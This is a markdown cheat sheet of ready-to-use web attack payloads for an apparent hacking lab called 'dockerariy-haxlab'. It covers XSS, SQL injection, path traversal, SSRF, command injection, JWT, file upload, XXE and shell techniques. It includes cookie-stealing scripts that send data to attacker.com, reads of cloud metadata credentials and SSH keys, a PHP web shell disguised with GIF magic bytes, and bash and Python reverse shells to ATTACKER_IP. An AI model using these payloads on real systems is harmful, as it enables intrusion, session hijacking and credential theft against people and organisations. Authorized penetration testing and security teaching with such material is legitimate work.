# 💣 Web Attack Payloads Cheatsheet
**dockerariy-haxlab — authorized testing only**

---

## XSS Payloads

```html
<!-- Basic -->
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>

<!-- Filter bypass -->
<ScRiPt>alert(1)</ScRiPt>
<script>alert`1`</script>
<img src=x onerror="alert&#40;1&#41;">
"><svg/onload=alert(1)//

<!-- Cookie stealing -->
<script>document.location='http://attacker.com/steal?c='+document.cookie</script>
<img src=x onerror="fetch('http://attacker.com/?c='+btoa(document.cookie))">

<!-- DOM XSS -->
javascript:alert(1)
#<img src=x onerror=alert(1)>
```

---

## SQL Injection Payloads

```sql
-- Auth bypass
' OR '1'='1
' OR 1=1--
admin'--
' OR 1=1#

-- UNION discovery
' ORDER BY 1--
' ORDER BY 2--
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--

-- Data extraction (MySQL)
' UNION SELECT table_name,NULL FROM information_schema.tables--
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'--
' UNION SELECT username,password FROM users--

-- Blind (boolean)
' AND 1=1--  (true)
' AND 1=2--  (false)
' AND SUBSTRING(username,1,1)='a'--

-- Time-based blind
' AND SLEEP(5)--
'; WAITFOR DELAY '0:0:5'--  (MSSQL)
' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--  (Oracle)
```

---

## LFI / Path Traversal

```
../../../etc/passwd
....//....//etc/passwd
%2e%2e%2f%2e%2e%2fetc%2fpasswd
..%2F..%2Fetc%2Fpasswd

# Useful files
/etc/passwd
/etc/hosts
/etc/shadow        (if readable)
/proc/self/environ
/proc/self/cmdline
/var/log/apache2/access.log
/var/log/nginx/access.log
/root/.ssh/id_rsa
/home/user/.bash_history
```

---

## SSRF Targets

```
# AWS metadata
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/

# GCP metadata
http://metadata.google.internal/computeMetadata/v1/

# Azure metadata
http://169.254.169.254/metadata/instance

# Internal services
http://localhost:6379      (Redis)
http://localhost:9200      (Elasticsearch)
http://localhost:8500      (Consul)
http://localhost:2375      (Docker API)
http://0.0.0.0:22

# File read
file:///etc/passwd
dict://localhost:6379/info
```

---

## Command Injection

```bash
# Basic
; whoami
| whoami
& whoami
&& whoami
`whoami`
$(whoami)

# Filter bypass
w'h'o'a'm'i
who$()ami
/bin/w\hoami

# Out-of-band
; curl http://attacker.com/$(whoami)
; ping -c 1 $(whoami).attacker.com
```

---

## JWT Attacks

```bash
# Decode JWT (no verify)
echo "PAYLOAD_BASE64" | base64 -d

# Algorithm confusion: change alg to none
{"alg":"none","typ":"JWT"}

# HS256 brute with hashcat
hashcat -a 0 -m 16500 jwt.txt wordlist.txt

# Common weak secrets
secret, password, 123456, jwt_secret, your-256-bit-secret
```

---

## File Upload Bypass

```
# Extension bypass
shell.php.jpg
shell.php%00.jpg
shell.pHp
shell.php5
shell.phtml
shell.shtml

# MIME type: set Content-Type: image/jpeg while uploading .php

# Magic bytes: prepend GIF89a; to PHP shell
GIF89a; <?php system($_GET['cmd']); ?>
```

---

## XXE Payloads

```xml
<!-- Basic file read -->
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>

<!-- SSRF via XXE -->
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<root><data>&xxe;</data></root>

<!-- Blind OOB XXE -->
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://attacker.com/xxe">]>
<root>&xxe;</root>
```

---

## Useful One-Liners

```bash
# Reverse shell (bash)
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1

# Python reverse shell
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("IP",4444));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'

# Upgrade shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
# then: Ctrl+Z → stty raw -echo; fg → export TERM=xterm

# Directory brute
ffuf -u http://target/FUZZ -w /usr/share/wordlists/dirb/common.txt
gobuster dir -u http://target -w /usr/share/wordlists/dirb/common.txt

# Subdomain brute
ffuf -u http://FUZZ.target.com -w subdomains.txt -H "Host: FUZZ.target.com"
```
